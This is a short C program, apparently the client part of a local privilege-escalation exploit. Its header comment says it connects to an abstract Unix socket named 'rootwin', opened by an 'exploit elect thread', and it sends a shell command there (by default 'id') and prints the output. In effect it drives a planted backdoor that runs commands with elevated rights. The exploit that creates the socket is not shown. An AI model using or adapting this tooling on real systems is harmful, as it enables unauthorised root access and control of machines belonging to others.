/* rootwinc — connect to @rootwin (exploit elect thread), run a command */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stddef.h>
#include <sys/socket.h>
#include <sys/un.h>
int main(int argc, char **argv) {
    int s = socket(AF_UNIX, SOCK_STREAM, 0);
    if (s < 0) { perror("socket"); return 1; }
    struct sockaddr_un sa; memset(&sa, 0, sizeof sa);
    sa.sun_family = AF_UNIX;
    sa.sun_path[0] = 0;
    strncpy(sa.sun_path + 1, "rootwin", sizeof(sa.sun_path) - 2);
    socklen_t len = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + 7);
    if (connect(s, (struct sockaddr *)&sa, len) < 0) { perror("connect"); return 1; }
    const char *cmd = (argc > 1) ? argv[1] : "id";
    dprintf(s, "%s\n", cmd);
    shutdown(s, SHUT_WR);
    char buf[4096]; ssize_t n;
    while ((n = read(s, buf, sizeof buf)) > 0) { ssize_t w = write(1, buf, (size_t)n); (void)w; }
    close(s);
    return 0;
}
